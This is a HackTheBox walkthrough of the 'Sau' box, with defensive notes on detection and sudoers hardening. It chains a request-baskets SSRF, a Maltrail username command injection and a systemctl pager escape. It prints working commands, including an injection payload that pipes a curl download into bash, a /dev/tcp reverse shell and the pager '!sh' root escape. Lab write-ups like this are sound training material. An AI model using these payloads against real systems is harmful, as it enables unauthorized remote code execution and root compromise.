# Sau — HackTheBox

| Field | Value |
|---|---|
| Platform | HackTheBox |
| Difficulty | Medium |
| Category | Web → Linux PE (chained CVEs) |
| Date solved | 2024-11-03 |
| Time spent | ~5h (got stuck on the SSRF for ~1h) |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

Sau was my first medium box that explicitly chained two CVEs to land foothold. I'd been reading some CERT-UA bulletins on Sandworm activity for thesis research and a couple of those reports describe SSRF-into-internal-tool chains that mirror exactly this shape: external-facing app with a forward/proxy primitive, used to reach an internally-bound vulnerable service. I wanted to walk through the same pattern in a controlled lab.

So: SSRF practice was the goal. The fact that the SSRF lands on Maltrail (a malicious-traffic detector!) made it a slightly funnier target — the defensive tool itself becoming the foothold.

## Recon

```bash
sudo nmap -p- -sC -sV -oN nmap-sau 10.10.11.224
```

```
22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.7
80/tcp   filtered http
55555/tcp open  unknown
```

Port 80 filtered (unusual), 55555 open with an unknown service. Browsing to `http://10.10.11.224:55555` showed a request-baskets login page:

```
request-baskets v1.2.1
```

Quick search confirms request-baskets v1.2.1 is vulnerable to **CVE-2023-27163** — Server-Side Request Forgery via the `forward_url` setting on a basket. There's a public PoC. Read the CVE details and the project's commit log to understand the fix; armed with that, I had a clear plan for the SSRF.

## Step 1: SSRF via request-baskets

A short conceptual aside on SSRF: server-side request forgery is what happens when an external user can make the *server* send HTTP requests on the user's behalf, against URLs the server can reach but the user cannot. Classic targets: cloud-metadata endpoints (`169.254.169.254`), internal admin panels, internal-only services. Chains beautifully when the internal target has its own auth-bypass or RCE.

`request-baskets` is a webhook-debugging tool. You create a "basket" (named bucket) and HTTP requests to that bucket are stored for inspection. It also has an **optional** `forward_url` setting per basket: if set, the basket forwards every incoming request to that URL and stores the response. That `forward_url` is the SSRF primitive — pre-1.2.2, the project didn't validate the destination, so you could point it at `http://localhost:8338` and the server would dutifully proxy to it.

Setting up the SSRF basket:

```bash
curl -X POST "http://10.10.11.224:55555/api/baskets/leak" \
  -H "Content-Type: application/json" \
  -d '{"forward_url":"http://localhost:80","proxy_response":true,"insecure_tls":false}'
```

`proxy_response: true` is the key — the basket returns the response from the forwarded URL back to the requester. Now sending requests to `/leak` on the request-baskets host actually reaches `localhost:80` on the target and returns the response.

Try it:

```bash
curl http://10.10.11.224:55555/leak/
```

That returned what looked like a Maltrail login page — internal port 80 is hosting Maltrail, and the nmap "filtered" was firewall behaviour preventing direct external access. Through the SSRF-proxy, I now had reach.

## Step 2: Maltrail RCE via the username field

Maltrail before 0.53 has an unauthenticated command-injection vulnerability in its `/login` endpoint: the `username` parameter gets interpolated into a shell context (`subprocess.check_output` with `shell=True` and unsanitised input) inside a logging-style helper. Public PoC widely available; the payload is straightforward bash injection.

```bash
PAYLOAD='" || $(curl 10.10.14.5/r.sh|bash) || "'
curl "http://10.10.11.224:55555/leak/login" \
  --data-urlencode "username=$PAYLOAD" \
  --data-urlencode "password=test"
```

`r.sh` on my listener served a reverse shell:

```bash
# r.sh
bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'
```

Catch shell:

```bash
puma@sau:~$ id
uid=1000(puma) gid=1000(puma) groups=1000(puma)
```

User flag in `/home/puma/user.txt`.

A quick note about the conceptual lesson here: command-injection via Python's `subprocess.check_output(..., shell=True)` is one of those anti-patterns that keeps reappearing in security tools and admin UIs. The 2010s pattern of "we'll just shell out to grep/awk for this" inside web apps directly leads to exactly this CVE shape. The Maltrail patch was just to use `shell=False` and pass arguments as a list — the boring correct fix.

## Step 3: PE — sudo systemctl pager escape

`sudo -l`:

```
puma@sau:~$ sudo -l
Matching Defaults entries for puma on sau:
    env_reset, mail_badpass, secure_path=...

User puma may run the following commands on sau:
    (root) NOPASSWD: /usr/bin/systemctl status trail.service
```

Ran it once to see what happens:

```bash
sudo /usr/bin/systemctl status trail.service
```

Output was multi-line and `systemctl` automatically piped it into `less` (the default pager) because the output exceeded the terminal height. **That's the entire vulnerability.** Once `less` is open, you press `!` to spawn a shell — and because systemctl is being run via sudo, that shell inherits root.

Practical:

```bash
sudo /usr/bin/systemctl status trail.service
# (less opens, content scrolls)
# press: !sh
```

```
root@sau:/home/puma# id
uid=0(root) gid=0(root) groups=0(root)
```

Root flag at `/root/root.txt`.

A short conceptual aside on this PE primitive: pagers (`less`, `more`, `view`, `man`'s pager) inherit the calling process's privileges and have shell-escape primitives by design (`!cmd`, `:!cmd` in vim-likes). When a sudoers entry runs a command whose output is auto-piped through a pager, you've effectively granted root shell to whoever can trigger long output. The fix is either `--no-pager` on the systemctl call (which the sudoers entry doesn't enforce), `Defaults env_reset` plus a controlled PAGER env, or — the boring correct one — don't put diagnostic commands in sudoers at all.

This is a PE shape worth remembering for blue-team reviews: any time a sudoers entry invokes a command that emits screenfuls of text, ask "what's the pager?". Common offenders: `systemctl status`, `journalctl`, `man`, `less` (obvious), `git log`, `git diff`, `crontab -l` (some distributions). Not all of them auto-pipe, but enough do.

## What I learned

**1. Chained-CVE boxes are realistic — real APT campaigns chain SSRF + auth-bypass + pager-escape as standard practice.** Reading public Sandworm and FIN7 incident reports, the kill-chain shape is consistently: external-facing app with a request-forwarding primitive → internal vulnerable service → local PE off a sudoers-allowlisted diagnostic. Sau compresses that into one box. For SOC detection it's worth thinking about each link separately:
- SSRF: alert on outbound HTTP from web-app servers to non-allowlisted destinations.
- Internal Maltrail-style RCE: alert on `subprocess.check_output` style anomalous shell-character payloads on POST bodies.
- Pager-escape: process-tree alerts on `less` / `more` / `view` spawned with parent UID 0 from a sudoers context.

**2. Sudo allowlists for diagnostic commands are a recurring PE foothold.** Adding "any sudo entry containing `systemctl status`, `journalctl`, `tail -f`, `less`, `more`, `man`" to my "things to flag in client sudoers" notes for future Brights audit work. The hardening fix is `--no-pager` on the sudoers command line, but better yet: don't grant sudo for diagnostic-only commands at all; use `journalctl` group permissions or read-only systemd D-Bus access instead.

## Things I tried that didn't work

A frustrating ~1h sidetrack on Step 1: I wasted time trying to brute-force the request-baskets API token before realising **basket creation doesn't require auth in v1.2.1** — only basket *administration* does. The PoC was right there in the CVE notes; I should've read more carefully before going down the brute-force rabbit hole. Lesson: read the CVE details fully before improvising.

Also tried running the Maltrail injection through the SSRF as a GET-with-querystring before realising the login endpoint is POST-only — wasted 10 minutes on 405 responses before fixing it.

## References

- CVE-2023-27163 (request-baskets SSRF): public PoC + advisory.
- Maltrail GitHub project — fixed commit on the `username` field is searchable in `git log`.
- GTFOBins — `systemctl` page documents the pager-escape primitive: <https://gtfobins.github.io/gtfobins/systemctl/>.

A genuinely satisfying box. The chained-CVE shape feels real and the pager-escape PE is one of those primitives that, once you know it, you start spotting in client sudoers reviews everywhere.
